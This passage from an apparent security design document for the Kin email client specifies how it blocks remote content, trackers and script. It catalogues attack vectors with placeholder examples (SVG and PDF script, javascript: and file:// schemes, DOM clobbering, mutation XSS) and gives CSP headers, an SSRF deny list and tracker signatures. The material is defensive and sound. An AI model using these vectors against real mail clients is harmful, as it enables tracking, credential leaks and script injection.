| X9 | vCards | `PHOTO;VALUE=uri:https://t.example/p.jpg`, `LOGO`, `SOUND`, `KEY;VALUE=uri:…`, `URL:` (RFC 6350) | Fetch at display | Embedded `data:` photos only; URIs shown as gated links |
| X10 | HTML attachment opened in the app | `report.html` with scripts, frames, links | Everything, in Kin's origin if navigated to a same-origin `blob:` | Render through the same pipeline and frame; never navigate to a `blob:`/`data:` document; downloads carry `Content-Disposition: attachment`, `X-Content-Type-Options: nosniff`, `Content-Security-Policy: sandbox` |
| X11 | SVG attachment | `<svg><image href="https://t.example/p"/><script>…</script><?xml-stylesheet href="https://t.example/s.css"?></svg>` | As a document: scripts and external loads. As an image: nothing (SVG-as-image is isolated; u08 never fired [M]) | Preview only as `<img>` from a frame-minted `blob:` (SVG as an image runs no script and loads nothing); `svg-hush` 0.9.7 when an SVG must be kept as SVG ("filters all URLs to be same-origin only" [V README]); `resvg` only for SVG files the user owns, never SVG from mail (`$R/ecosystem.md` §4.22) |
| X12 | PDF attachment | OpenAction JavaScript (`app.launchURL`, `this.submitForm`), `/URI` and `/GoToR` actions, XFA, `/Launch` | Fetch or navigation at open, in viewers that run PDF script | PDF.js (an allowed JavaScript island) with scripting and `eval` disabled, inside a frame with `connect-src 'none'` (bytes and font data passed in), links through the gate; never the browser's built-in viewer for untrusted PDFs, which is outside Kin's CSP [A] |
| X13 | Nested `message/rfc822` | A forwarded newsletter as an attachment | Its own remote content, under a sender that was never authenticated | Its own remote-reference table and approval; never inherits the outer sender's "always"; "always" is not offered for the inner sender (no DMARC verdict exists for it) |
| X14 | External bodies | `Content-Type: message/external-body; access-type=URL; URL="https://t.example/x"` (RFC 2046 §5.2.3); `X-Mozilla-External-Attachment-URL` | Fetch at display (Thunderbird CVE-2025-3932, CVE-2026-118174) [V NVD] | Never followed; shown as a gated link |
| X15 | `cid:` and `Content-Location` | `<img src="cid:logo@x">`; `Content-Location: https://news.example/i/` + `<img src="hero.jpg">` | RFC 2557 §8.2(e) tells a client to "retrieve the URI referenced resource … through ordinary Internet lookup" when no part matches [V rfc2557.txt:709-755] | Resolve against parts of the same message only (Thunderbird's rule 1 "load if same message" [V]); anything unmatched is a remote reference, gated |
| X16 | `data:` URLs | `<img src="data:image/svg+xml,…">`, `data:text/html,…` | SVG-as-image is inert, but `data:` documents are not | Allowed only for `image/png`, `image/jpeg`, `image/gif`, `image/webp` up to a size cap; everything else dropped |
| X17 | Script and unusual schemes | `javascript:`, `vbscript:`, `livescript:`, `file://host/share`, `\\host\share`, `smb:`, `ms-msdt:` and other OS handlers, `intent:`, `view-source:`, `mhtml:`, `ftp:`, `ws:` | Script execution; NTLM credential leak on Windows (Outlook CVE-2023-23397 [R]; Thunderbird CVE-2026-118174 [V]) | Link schemes: `http`, `https`, `mailto` (optionally `tel` behind the gate); any other scheme becomes text |
| X18 | Read receipts | `Disposition-Notification-To: <t@t.example>` (RFC 8098) | "Opened, and when" by mail | Never automatic; `MDN/send` (RFC 9007) only on explicit user action |
| X19 | Certificate-validation backchannels | S/MIME signer certificate with attacker OCSP, CRL distribution point or AIA `caIssuers` URLs | Open time to the attacker's server (EFAIL §7 lists OCSP and CRL among backchannels [V]) | No network during verification at render; revocation data refreshed by the server on a schedule, never per message view |
| X20 | Key discovery on view | Signed message triggers a WKD or keyserver lookup when opened | The open | Lookups at ingest or on explicit action only (the E2EE report owns key discovery) |
| X21 | Logos and avatars | BIMI `l=` SVG URL; Gravatar by address hash | The open, to the logo host or to a third party, and the sender address hash to Gravatar | Initials or locally cached images; BIMI, if ever shown, fetched by the server at delivery once per domain (not through the message proxy, which refuses SVG), shown only as an `<img>` (SVG as an image), cached per domain |
| X22 | DOM clobbering | `<img name="getElementById">`, `<form id="x"><input name="attributes">`, `<a id="defaultView">` | Corrupts scripts that share the document | No app script shares the content's document (the bootstrap holds closure references only); `id` rewritten with a per-message prefix (`kin-<msgid>-…`) together with the selectors that use it; `name` never emitted |
| X23 | Mutation XSS families | Namespace confusion through `svg`/`math`/`foreignObject`/`annotation-xml`/MathML text integration points; raw-text and RCDATA elements (`title`, `textarea`, `xmp`, `iframe`, `noembed`, `noframes`, `noscript`, `style`, `script`, `plaintext`); `template` content; `select`/`selectedcontent` re-cloning; table foster-parenting (h52); excessive nesting | Script in the renderer after a sanitize-serialize-parse round trip (section 5.2 lists the advisories) | No round trip on the display path: html5ever's tree becomes DOM nodes directly; `svg` and `math` dropped with their subtrees; depth and node-count limits; the HTML export path (7.8) is tested for `parse(serialize(t)) == t` |
| X24 | Conditional CSS as fingerprint | `@media (prefers-color-scheme: dark)`, `@media (min-resolution: 2dppx)`, `@supports`, `@container` | Device and settings, but only if something fetches | Nothing in the frame fetches; images are never conditional (c23 rule) |
| X25 | Reading-time and scroll beacons | `animation-delay`, `transition-delay`, `animation-timeline: scroll()` (c41), `loading=lazy` (h47) | Reading time and depth, once images are allowed | Properties dropped; approved images fetched in one batch at approval, never lazily, never on interaction |
| X26 | New request-making features | Speculation rules (h60, h61), `attributionsrc` (h62), `browsingtopics`, `fetchLater()`, `<portal>`, `<fencedframe>`, CSS `src()` | Requests outside fetch directives | Allowlist: no `script` element of any type, no unknown element or attribute, no unknown CSS function |
| X27 | Browser DNS prefetch of hostnames | `<link rel=dns-prefetch>` (h26: measured DNS lookup through CSP); anchors (h33: no lookup in Chrome 158) | Open time to the hostname's authoritative DNS server | No `link` element; anchors carry no hostname (7.7) |
| X28 | Link previews and unfurling | A UI feature fetching `og:` data for links in a message | The open, from Kin's server | Never automatic; on request only, through the proxy, labelled as a visit |

`$R/mail.md` threat T16 already rules out server components that follow URLs found in mail (URL
redirector resolution off in Rspamd, RFC 8058 one-click POST only on user action) [V
`$R/mail.md:815`]; X28 extends that rule to the product surface.

---

## 4. Enforcement architecture

### 4.1 Threat model

| Party | Wants | In scope |
|---|---|---|
| Sender, ESP, embedded tracker | Open event and time, recipient token, IP and location, device and settings, reading time and depth, clicks, forwarding | Yes: the main adversary |
| Spoofing sender | To inherit a trusted sender's approval | Yes (D10) |
| Targeted attacker | Script in Kin's origin (session, other mail), decrypted plaintext of sealed or PGP mail (EFAIL), NTLM hashes, SSRF into Kin's network through the proxy | Yes |
| Kin server at the moment of delivery | Plaintext of inbound mail | Not defended here; the E2EE design states plaintext exists in RAM at delivery (`$R/e2ee.md` §6.1) |
| Browser vulnerabilities, malicious extensions | Anything | Limit blast radius only (opaque origin, no network in the frame) |

### 4.2 The five layers and what each one guarantees

| Layer | Where | Guarantees (and the evidence) | Does not guarantee |
|---|---|---|---|
| **(a) Ingest sanitizing** | Server, in RAM, before sealing (step 7 of the E2EE ingest path: "lists remote resources and tracker verdicts … nothing is fetched") | Previews, notification text, list-view summary and the remote-content report are computed once, contain no live reference, and are sealed with the message; tracker verdicts are consistent across devices | Rendering (the client re-sanitizes); sender-encrypted mail (invisible to the server); third-party IMAP/JMAP clients, which receive the original HTML |
| **(b) Client sanitizing** | `kin-sanitizer` compiled to wasm32 in the engine worker (`$R/client.md` threading model) | By the type of its output (4.4): the render tree holds no URL, no element outside a fixed table, no event handler, no script, no CSS function outside an allowlist. Remote references are recorded, never emitted. Works offline and on decrypted parts | A misclassification can drop content (fidelity) or misreport a tracker; it cannot put a URL into the tree because no tree type can hold one |
| **(c) Rendering surface** | Opaque-origin frame, `sandbox="allow-scripts"` (attribute and header), constant Kin-served document with its CSP as headers, built from the tree by a fixed-table builder that styles only through CSSOM | Measured: every fetch-directive request blocked (88 of 88 under C3/C4); no `Referer` from an opaque origin (91 of 91 requests in C1 had none); inline handlers and foreign scripts blocked by the hash-only `script-src`; no access to Kin's cookies, storage or DOM | Measured: link hints (`prerender`, `preconnect`, `dns-prefetch`), `iframe`/`frame` pre-connects and meta refresh pass CSP (C3, C4, C6). The design relies on (b)'s element table to make them unrepresentable |
| **(d) Proxy** | `kin-rcproxy`, in-process or separate (4.6) | Upstream never sees the reader's IP, User-Agent, Accept-Language, cookies or Referer; each approved resource is fetched at most once per message, so reopening is invisible; no request reaches non-global address space; only bounded, transcoded raster images come back | Hiding the per-recipient token (the URL is the token) or the time of a fetch made at approval while reading |
| **(e) Tracker blocking after approval** | Classifier inside `kin-sanitizer`, list data versioned with the client | Known vendor patterns, structural pixels (declared or computed size up to 2x2, hidden by CSS) and URLs carrying the recipient's address or its hashes are never fetched, even after approval | Unknown trackers that look like content (personalized banners, live countdown images) are fetched after approval, through (d) |

G0 before approval follows from (b) **or** (c) for every vector class that CSP governs, and from
(b)'s element table alone for the link-hint, frame and refresh class; the table is a compile-time
constant that a unit test enumerates (8.2). After approval the frame still has no network: approval
changes only which bytes the engine fetches through (d) and hands to the frame, as `$R/client.md`
decision 9 also specifies ("The frame never touches the network"). The rejected alternative is a
frame whose CSP admits the proxy after approval: interaction-driven CSS (`:hover`, animations,
`loading=lazy`) could then time requests to the proxy, which either relays the timing upstream or
must already have fetched everything, i.e. the batch fetch anyway.

### 4.3 Comparing the render options (the brief's srcdoc / origin / CSP-delivery questions)

| Option | Measured or known behaviour | Verdict |
|---|---|---|
| Sanitized HTML string in `srcdoc`, sandbox without scripts, meta CSP (C3) | 6 CSP-proof leaks if any link/frame survives the sanitizer; the browser re-parses (RFC 8621 §9.2: "to filter with 100% accuracy, you need to use the same parser that the HTML rendering engine will use" [V rfc8621.txt:4916-5051]); inherits the embedder's CSP and referrer policy; meta CSP cannot carry `sandbox`, `frame-ancestors` or `report-uri`, and does not cover what precedes it [V csp3-ed.txt:795-812] | Fallback only |
| Same, with `allow-same-origin` and a parent-built DOM (builder_test) | Works in Chrome; Safari blocks parent listeners (WebKit 218086); `Referer` = app origin (C3s) | Rejected |
| Opaque frame with scripts, content via `innerHTML` (C6) | Adds meta refresh to the leak set (`allow-scripts` lifts the automatic-features flag) | Rejected |
| Opaque frame with scripts, content via `DOMParser` + adoption (C7) | Different leak set (h63, h16, h18); still the browser parser on sender markup. `$R/client.md` §1.9 measured the same insertion followed by a JavaScript second-line filter that removes a named set of elements (`script, link, meta, base, iframe, frame, frameset, object, embed, form, svg, math, template, noscript, portal, fencedframe`) and `on*`, `srcset`, `ping`: nothing leaked [M there] | Workable, but the filter is a denylist; superseded by the typed tree |
| **Opaque frame with scripts, typed tree, fixed-table builder, document served with header policy** (D2, D3) | No sender markup ever reaches a parser; elements limited to the table (an allowlist by construction); styles only through CSSOM, so the frame runs under `style-src 'none'` [M 1.5]; images as frame-minted `blob:`; clicks handled inside the frame and posted to the parent (no dependency on WebKit 218086); header `sandbox` keeps the document sandboxed even if the attribute is lost; one cacheable document for all messages, precached by the service worker for offline use (R16) | **Recommended** |
| The same frame as a `srcdoc` skeleton with a meta CSP | Blocking measured identical (C3 = C4); needs no URL at all; but a lost `sandbox` attribute leaves it same-origin with the shell, where only the CSP and the typed builder stand between the message and the app | Fallback (for example in an embedding that cannot serve the frame document) |
| The served document on the user-content host (`$R/cloud.md` `usercontent_hostname`, default subdomain `u`; `$R/client.md` §5.3 prefers it when present) | Also cross-origin to the shell if the sandbox is lost; but a subdomain is the same site, so no process isolation, and the shell's service worker cannot precache it for offline use [R for service worker scope] | Use only when it is a separate registrable domain |
| Separate registrable domain for content (CryptPad's two origins, `$R/cryptpad.md` §6.1) | Process isolation under site isolation against renderer bugs; CryptPad's CSP contained a 2026 sanitizer bypass (CVE-2026-26028) [V via cryptpad.md]; costs a second domain, certificate and DNS for every self-hoster, "cannot run in a subfolder", and a 51-test self-check page; offline needs its own caching | The hardened option for the hosted service [A]; not the default because R2/R11 make every extra name a setup step |

### 4.4 The render tree and the builder (layers b and c)

Rust shapes (illustrative; `kin-sanitizer` crate, shared by server and `wasm32`) [A]:

```rust
pub struct Rendered {
    pub tree: Vec<Node>,              // arena, index 0 = message root
    pub refs: Vec<RemoteRef>,         // everything that would have fetched
    pub links: Vec<LinkRef>,          // every hyperlink, cleaned and unwrapped
    pub parts: Vec<PartRef>,          // cid:/Content-Location matches inside this message
    pub report: Report,               // counts, tracker names, cleaned parameters
    pub text: String,                 // plain-text projection for previews, search, notifications
    pub folds: Vec<Fold>,             // quoted text and signatures ($R/client.md §5.6)
    pub colors: ColorProfile,         // dark-mode adaptation computed in Rust ($R/client.md §5.5)
    pub sanitizer: SanitizerVersion,  // cache key component; cached trees are rebuilt on upgrade
}
// `refs` numbering is the contract with ingest: the same crate produces it on both sides, and CI
// checks that the client's list equals the ingest list for the corpus ($R/client.md §5.7).
pub enum Node { El { tag: Tag, attrs: Vec<Attr>, kids: Vec<u32> }, Text(String) }
#[repr(u8)] pub enum Tag { A, Abbr, Address, B, Bdi, Bdo, Blockquote, Br, Caption, Center, Cite, Code,
    Col, Colgroup, Dd, Del, Dfn, Div, Dl, Dt, Em, Figcaption, Figure, Font, H1, H2, H3, H4, H5, H6, Hr,
    I, Img, Ins, Kbd, Li, Mark, Ol, P, Pre, Q, S, Samp, Small, Span, Strike, Strong, Sub, Sup, Table,
    Tbody, Td, Tfoot, Th, Thead, Time, Tr, Tt, U, Ul, Var, Wbr }   // nothing else exists
pub enum Attr { Dir(Dir), Lang(Bcp47), Title(String), Alt(String), Class(Vec<Ident>), Id(Ident),
    Width(Len), Height(Len), Align(Align), VAlign(VAlign), ColSpan(u16), RowSpan(u16),
    CellPadding(u16), CellSpacing(u16), Border(u16), BgColor(Rgba), Color(Rgba), Face(Vec<Family>),
    Size(u8), Start(i32), ListType(ListType), Style(Vec<Decl>),
    Link(u32),      // index into `links`; becomes href="#kin-l-<n>"
    Image(u32) }    // index into `refs`/`parts`; becomes a blob: URL minted in the frame, or a placeholder
pub enum Decl { Color(Rgba), BackgroundColor(Rgba), BackgroundImage(u32), FontFamily(Vec<Family>),
    FontSize(Len), FontWeight(u16), FontStyle(FontStyle), LineHeight(Len), TextAlign(TextAlign),
    TextDecoration(TextDecoration), Margin(Sides<Len>), Padding(Sides<Len>), Border(Sides<BorderSide>),
    Width(Len), Height(Len), MaxWidth(Len), Display(Display), VerticalAlign(VAlign), /* … */ }
```

No variant stores a URL, a free-form CSS value, or an element name. Each `Decl` is written by
Kin's own CSS serializer as one `(property, value)` pair and applied with `style.setProperty`, so
`url(` can only appear for `BackgroundImage`, and then only with a frame-minted `blob:` URL. Style
blocks (`<style>` in head, common in newsletters) are parsed with `cssparser`, reduced to rules
whose selectors use type, class, id, descendant and child combinators and
`:first-child`/`:last-child`/`:nth-child()`, rewritten under the message root, and applied as one
constructable stylesheet (`document.adoptedStyleSheets`) from Kin's serializer output; no `style`
attribute and no `<style>` element is ever created, and both would be inert under `style-src 'none'`
[M 1.5].

Wire format to the frame: a flat opcode stream (`open(tag)`, `attr(code, value)`, `text(s)`,
`close`, `img(slot)`, `link(n)`), produced in the worker and posted as a transferred buffer. The
frame bootstrap (a JavaScript island of about 2 KB, as `$R/client.md` already plans one) holds two
constant arrays (tag names, attribute names), checks `event.origin` against Kin's origin, builds
into a detached container, swaps it in, then:

- **images:** on `{slot, bytes, mime}` from the parent it mints `URL.createObjectURL(new Blob([bytes], {type: mime}))`
  inside the frame (parent-minted blob URLs fail in an opaque frame [M 1.5]);
- **links:** one capturing `click`/`auxclick`/`keydown(Enter)` listener posts `{link: n}` to the
  parent and cancels the event; anchors carry only `href="#kin-l-<n>"`;
- **size:** a `ResizeObserver` posts the height;
- uses no `innerHTML`, `insertAdjacentHTML`, `DOMParser`, `document.write`, `eval`, `setAttribute`
  with a name outside its array (and never for `style`), or named property access on
  `window`/`document`.

The parent creates `<iframe sandbox="allow-scripts" src="/_frame/mail.<build-hash>.html"
referrerpolicy="no-referrer" allow="" title="Message">` (the element `$R/client.md` §5.3 specifies),
with no `allow-same-origin`, `allow-popups`, `allow-forms`, `allow-modals`, `allow-downloads` or
`allow-top-navigation*`. The document is constant (only the bootstrap), so it is cacheable,
precached by the shell's service worker for offline use, and served with:

```http
Content-Security-Policy: sandbox allow-scripts; default-src 'none'; script-src 'sha256-<bootstrap>';
  img-src blob: data:; style-src 'none'; font-src 'none'; media-src 'none'; object-src 'none';
  frame-src 'none'; worker-src 'none'; connect-src 'none'; manifest-src 'none'; form-action 'none';
  base-uri 'none'; frame-ancestors <shell origin>; require-trusted-types-for 'script'; trusted-types 'none'
Referrer-Policy: no-referrer
Permissions-Policy: camera=(), microphone=(), geolocation=(), autoplay=(), fullscreen=(), payment=(),
  usb=(), hid=(), serial=(), midi=(), display-capture=(), clipboard-read=(), publickey-credentials-get=(),
  browsing-topics=(), attribution-reporting=(), idle-detection=()
X-Content-Type-Options: nosniff
X-DNS-Prefetch-Control: off
Cache-Control: public, max-age=31536000, immutable
```

Differences from the header set in `$R/client.md` §5.3: `sandbox allow-scripts` in the header (a
dropped attribute still yields an opaque origin); `style-src 'none'` instead of `'unsafe-inline'`,
which works because the builder styles only through CSSOM (`style.setProperty` and one
constructable stylesheet for the rewritten `<style>` rules; measured in Chrome, 1.5; the CI harness
confirms the other engines); `font-src` and `media-src` `'none'` instead of `blob: data:` (the tree
has no fonts or media); Trusted Types, which lock the bootstrap against a future edit that adds an
HTML sink (`$R/e2ee.md` D18 reports Trusted Types in all three engines since 2026).
`X-DNS-Prefetch-Control` is best effort (measured ineffective against `rel=dns-prefetch`,
harmless). The empty `allow` attribute delegates nothing; the `csp` iframe attribute (CSP Embedded
Enforcement) is experimental and Chromium-only [V mdn iframe.md] and adds nothing.

Fallback: the same bytes as a `srcdoc` skeleton with the policy in a meta element as the first
element (`<meta http-equiv="Content-Security-Policy" content="…">` minus `sandbox` and
`frame-ancestors`, which meta cannot carry [V csp3-ed.txt:795-806], plus
`<meta name="referrer" content="no-referrer">`); a `srcdoc` document also inherits the shell's
policy container, which only adds restrictions (the shell's `script-src` must then list the
bootstrap hash).

**What CSP can and cannot stop** (Chrome 158, this corpus):

| Stops | Does not stop |
|---|---|
| `img`, `srcset`, `picture`, `input type=image`, `video`/`audio`/`source`/`poster`, `object`/`embed`, all CSS `url()` and `image-set()` forms, `@import`, `@font-face`, `<link>` with `rel` `stylesheet`, `preload`, `prefetch`, `modulepreload` or `compression-dictionary`, SVG `<image>`/`feImage`/paint references, MathML resources, `script src`, inline script and handlers (`script-src` hash only), form submission (`form-action`), `<base>` (`base-uri`) | `<link rel=prerender>` (GET), `<link rel=preconnect>` (TCP), `<link rel=dns-prefetch>` (DNS), the speculative connection for `<iframe src>`/`<frame src>`, `<meta http-equiv=refresh>` once `allow-scripts` is set, user-initiated navigation (`navigate-to` was dropped from CSP; MDN's page is gone [V 404 in `$T/fetch/mdn/navigate-to.md`]) |

**How a link click leaves the sandbox:** frame posts `{link: n}` → parent looks up `links[n]`
(original, cleaned, unwrapped destination, visible text) → link gate (7.7) → the parent calls
`window.open(destination, "_blank", "noopener,noreferrer")` in the same task (the click's user
activation propagates to ancestors [R HTML activation model]) → the new tab has no opener and sends
no `Referer`. `mailto:` opens Kin's composer.

### 4.5 Where sanitizing happens, and when

| Moment | Runs | Output kept | Notes |
|---|---|---|---|
| Ingest (SMTP `DATA`, before `250`) | Server, RAM | Report, tracker verdicts, summary and preview text, all sealed (E2EE steps 7-9) | Same crate and version as clients; version stored |
| Render | Client WASM | Render tree cached in the local store, keyed by (blob id, sanitizer version, tracker-list version) | Authoritative for display; re-run on any version change, so a sanitizer advisory fix applies to old mail without a server migration (R17) |
| `Email/get` with `sanitizeHtml: true` (`$R/jmap.md` §9.1) | Server, hosted accounts only | none | For third-party clients; HTML export path (7.5), never Kin's own display path |
| IMAP `FETCH` of a rewritten body | Server, hosted accounts, opt-in | none | Optional "protect my other mail apps": remote URLs replaced by signed proxy URLs. Breaks DKIM and S/MIME signatures on the served copy, so only for unsigned parts and only in a separate view [A] |

### 4.6 The proxy (layer d)

**Interface.** Kin clients call a JMAP method (vendor capability, section 7.3)
`RemoteContent/fetch { accountId, emailId, refs: [refId] }`. In sealed accounts, where the server
cannot read the reference table, each ref carries `(url, ticket)` from the sealed summary: at ingest
the sanitizer mints `ticket = HMAC(K_proxy, account ‖ emailId ‖ n ‖ SHA-256(url))[0..16]` for every
remote reference, as `$R/e2ee.md` D23 specifies. The proxy fetches only URLs with a valid ticket, so
it is not an open fetcher for authenticated users, and it learns a URL when, and only when, the user
approves it. Client-sealed internal mail has no ticket; for it the proxy accepts the account owner's
request under the SSRF, size and rate limits below (`$R/e2ee.md` §13, R4 row). The response gives
one `blobId` per fetched resource, downloaded through the standard JMAP download endpoint with the
user's bearer token. In sealed accounts the proxy seals the bytes to the account's epoch inbound key exactly like inbound
mail (HPKE, `$R/e2ee.md` key hierarchy) and keeps no plaintext. For contexts without credentials
(rewritten bodies for third-party clients, 4.5) there is an HTTP form
`GET /rc/<accountId>/<emailId>/<refId>?e=<expiry>&s=<HMAC-SHA256(key_id || accountId || emailId || refId || sha256(url) || expiry)>`,
the Camo pattern (go-camo signs and validates an HMAC of the URL [V `$T/fetch/proxy/go-camo.md:37-54`]).

**Upstream request.** `GET` only; no cookie jar; no `Authorization`, `Referer`, `Origin`, client
hints, `X-Forwarded-For`, `Forwarded` or `Via`; no `If-None-Match`/`If-Modified-Since` (an ETag set
by a tracker is an identifier, and Kin never re-fetches anyway); `Accept: image/png,image/jpeg,image/gif,image/webp;q=0.9`;
no `Accept-Language`; one fixed published `User-Agent`, for example
`Kin-ImageProxy/1 (+https://<deployment>/.well-known/kin/imageproxy)`, with a page that explains the
fetcher (HEY documents its proxy the same way [V via inspiration.md]).

**Fetch once, store with the message.** Bytes are stored as a content-addressed blob attached to
the message (deduplicated by hash within the account); reopening, printing, other devices and
offline use read the blob, so the upstream sees exactly one request per resource per recipient.
Cross-account caching is not used: it would make one tenant's fetch observable to another through
timing, and per-recipient URLs never collide anyway [A].

**SSRF and DNS rebinding.** Resolve with Kin's own resolver (`hickory-resolver` 0.26.3), not the
system's. Refuse the URL if *any* returned address is in the deny set; connect to one allowed
address and pin it for the connection (SNI and `Host` from the URL), so no second resolution
exists to rebind. Deny set, generated at build time from the IANA special-purpose registries
(`$T/fetch/proxy/v4.csv`, `v6.csv`, 25 blocks each) [V]: every block whose "Globally Reachable" is
False (IPv4: `0.0.0.0/8`, `10.0.0.0/8`, `100.64.0.0/10`, `127.0.0.0/8`, `169.254.0.0/16`,
`172.16.0.0/12`, `192.0.0.0/24`, `192.0.2.0/24`, `192.88.99.2/32`, `192.168.0.0/16`, `198.18.0.0/15`,
`198.51.100.0/24`, `203.0.113.0/24`, `240.0.0.0/4`, `255.255.255.255/32`; IPv6: `::/128`, `::1/128`,
`::ffff:0:0/96`, `64:ff9b:1::/48`, `100::/64`, `2001::/23`, `2001:db8::/32`, `3fff::/20`,
`5f00::/16`, `fc00::/7`, `fe80::/10`), plus multicast (`224.0.0.0/4`, `ff00::/8`), plus the
embedded-IPv4 forms checked against the IPv4 set or refused (`64:ff9b::/96` NAT64, `2002::/16` 6to4,
`2001::/32` Teredo, `::/96` compatible), plus cloud specifics not covered by the registry (Azure's
`168.63.129.16` [R]; AWS IPv6 metadata `fd00:ec2::254` is inside `fc00::/7`), plus the operator's
own CIDRs and public addresses (configuration). go-camo's built-in list misses `0.0.0.0/8`,
`240.0.0.0/4`, multicast, NAT64 and 6to4 [V go-camo.md:176-212], which is why the list is derived
from the registry. URL rules: `http`/`https` only, ports 80 and 443 only, no userinfo, IDNA via the
WHATWG parser, at most 3 redirects each re-parsed, re-resolved and re-checked, no `https`→`http`
downgrade. `std::net::IpAddr::is_global` is still unstable [R], so the check is Kin's own table with
a test against the CSVs. `reqwest-ssrf-guard` 0.2.0 (MIT, 2026-09-28) and `url_jail` 0.2.0 exist
[V crates.io]; neither is needed for a 200-line guard, and the guard must sit in the connector
(resolve and pin), not only in URL validation.

**Limits and content.** Connect 3 s, total 10 s, response at most 10 MB per resource and 25 MB per
message, at most 200 resources per message [A]. Sniff magic bytes; accept PNG, JPEG, GIF, WebP;
decode with `image` 0.25.10 under `Limits` (dimensions at most 16,384, allocation cap) and
re-encode (PNG or WebP; animated GIF frame cap), which also strips metadata and neutralizes
polyglots; refuse SVG, as HEY does ("due to script execution risks" [V via inspiration.md]);
`$R/ecosystem.md` §4.22 likewise keeps `resvg` for SVG files the user owns, never for SVG from
mail. Serve with the stored
`Content-Type`, `X-Content-Type-Options: nosniff`, `Content-Security-Policy: default-src 'none'; sandbox`,
`Cross-Origin-Resource-Policy: same-origin`, `Cache-Control: private, max-age=31536000, immutable`.

**Why the proxy alone does not stop open tracking.** The tracker needs no IP address: the URL is
unique per recipient, so a request at time *t* means "this recipient opened at *t*" whoever makes it.
Gmail's proxy fetched on open with no cache (Valsorda 2013 [V]), so the sender still learns every
open. Only a fetch decoupled from opening removes the signal: Apple's MPP fetches "regardless of
whether you engage with the email" [V], Proton "as we receive them" [V]. Kin does that only where
the user has already said yes (D7): for an "always" sender, the ingest pipeline (hosted accounts) or
the background sync engine (sealed accounts) fetches approved, non-tracker resources when the
message arrives, so opening later causes nothing. For "load once" the fetch happens at approval;
the report says so ("the sender may learn you opened this").

**Hosting modes (R21) and serverless (R20).** One crate, three placements:

| Mode | Placement | Isolation |
|---|---|---|
| Single box (the Docker image, R11) | In-process task in the main binary | App-level guard; Postgres and the bucket on loopback or the compose network are in the deny set by default |
| Cluster | `kin rcproxy` as its own deployment from the same image | Its own subnet with internet egress only and no route to databases or the bus; network policy in the Terraform modules (R12) |
| Serverless | A function (Rust `lambda_http`), outside any VPC or in a VPC whose security groups deny internal CIDRs; responses to the bucket rather than the function payload | The Lambda runtime API listens on `127.0.0.1:9001` and must stay unreachable: loopback is in the deny set [R for the port] |

### 4.7 Tracker detection after approval (layer e)

Signals, in order, each recorded with a reason code in the report:

| Code | Signal | Example | Weight |
|---|---|---|---|
| `vendor` | Host or path shape from the list (section 6) | `t.hubspotemail…`, `/wf/open?upn=`, `*.awstrack.me/I0/` | decisive |
| `pixel` | Declared size at most 2x2 (attributes or CSS width/height), or zero | `<img width=1 height=1>` (MailTrackerBlocker's generic rule; HEY's "1x1 images") | decisive; blocking costs nothing visible |
| `hidden` | Hidden by CSS on the element or an ancestor: `display:none`, `visibility:hidden`, `opacity:0`, `max-height:0` with `overflow:hidden`, off-screen positioning, `font-size:0` container | hidden image at the end of the body | decisive |
| `css-pixel` | CSS background on an empty element of tiny size; Litmus-style CSS pixels (HEY's `LitmusCssPixelBlocker`) | `<div style="background:url(…);width:1px;height:1px">` | decisive |
| `recipient` | URL contains the recipient address or its MD5, SHA-1, SHA-256 (lower-cased), base64 or URL-encoded form | `…/o?e=5f4dcc3b5aa765d61d8327deb882cf99` | decisive |
| `token` | High-entropy path or query segment (at least 20 base64url/hex characters) on an image whose path looks like `/o/`, `/open`, `/track`, `/pixel`, `/beacon`, `/e/o/` | Mailgun `/o/eJ…` | strong |
| `learned` | Host that answered a proxied fetch with a 1x1 or fully transparent image before (deployment-wide host reputation; no per-user data) | | strong, after first sighting |
| `diff` | Optional: URL segments that differ between copies of the same campaign delivered to several recipients of the deployment, compared in RAM at ingest | | strong |

Blocked resources are never fetched, even after "load images". CNAME uncloaking (a branded tracking
host `click.shop.example` that is a CNAME of `r.us-east-1.awstrack.me` or `sendgrid.net`) is done by
the proxy at fetch time, i.e. only after approval, because resolving at ingest would itself contact
the sender's DNS for unapproved mail [A]; a resolved CNAME into a known tracker domain cancels the
fetch and teaches `learned`.

---

## 5. Rust building blocks, sanitizer history and design rules

### 5.1 Crates [V crates.io API responses saved today in `$T/fetch/crates/*.json`; wasm32 column M, section 1.6]

| Crate | Version (date) | Licence | wasm32 | Role in Kin | Fitness |
|---|---|---|---|---|---|
| `html5ever` | 0.40.1 (2026-09-14) | MIT OR Apache-2.0 | yes, 551 KB with rcdom | **Parser core** of `kin-sanitizer` (server and client) | Spec tree construction, used by Servo; no RustSec advisory page exists for it [V rustsec 404]. API churn: 0.37.0 (2026-01-09), 0.38.0 (01-22), 0.39.0 (03-13), 0.40.0 (09-11): pin it and keep it behind Kin's own `TreeSink` |
| `markup5ever_rcdom` | 0.40.1+unofficial (2026-11-05) | MIT OR Apache-2.0 | yes | Tests only | The "+unofficial" test DOM; write an arena sink instead (ammonia ships its own copy) |
| `cssparser` | 0.38.0 (2026-09-07) | MPL-2.0 | yes, 50 KB | **CSS tokenizer** for style attributes and blocks | Servo's tokenizer, 127 M downloads; MPL-2.0 is file-level copyleft, fine as an unmodified dependency of Apache-2.0 code [A legal reading] |
| `url` | 2.5.9 (2026-11-20) | MIT OR Apache-2.0 | yes | **WHATWG URL parsing** for every reference | The same algorithm browsers use, so u02-u09 resolve as in Chrome |
| `ammonia` | 4.2.5 (2026-11-13; also 4.1.9 and 3.3.5 that day) | MIT OR Apache-2.0 | yes, 889 KB | **Differential oracle** in tests; source of allowlists and test cases | See 1.4 and 5.2; not the engine (D4) |
| `lightningcss` | 1.0.0-alpha.72 (2026-07-20) | MPL-2.0 | yes with `getrandom_backend="wasm_js"`, 2.59 MB | none in the client; optional server-side CSS normalization | Too large for the client; still alpha |
| `css-sanitizer` | 0.6.0 (2026-10-15) | Apache-2.0 | not built | none | Policy layer over lightningcss; 1,226 downloads |
| `lol_html` | 3.0.3 (2026-10-28) | BSD-3-Clause | yes, 479 KB | none on the display path | "Low Output Latency streaming HTML rewriter/parser with CSS-selector based API", the Cloudflare Workers HTMLRewriter backend [V README]; a streaming tokenizer-level rewriter, not a tree builder, so it cannot reproduce foster-parenting or namespace switches [R] |
| `scraper` | 0.29.0 (2026-10-21) | ISC | yes, 549 KB | Test tooling | html5ever + selectors |
| `kuchikiki` | 0.8.2 stable; 0.8.9-speedreader (2026-07-13) | MIT | not built | none | Brave's fork of `kuchiki` (unmaintained, RUSTSEC-2023-0019 [V]) |
| `dom_query` / `dom_sanitizer` | 0.30.0 (2026-11-19) / 0.6.0 (2026-03-15) | MIT | not built | none | Young sanitizer on a popular DOM crate |
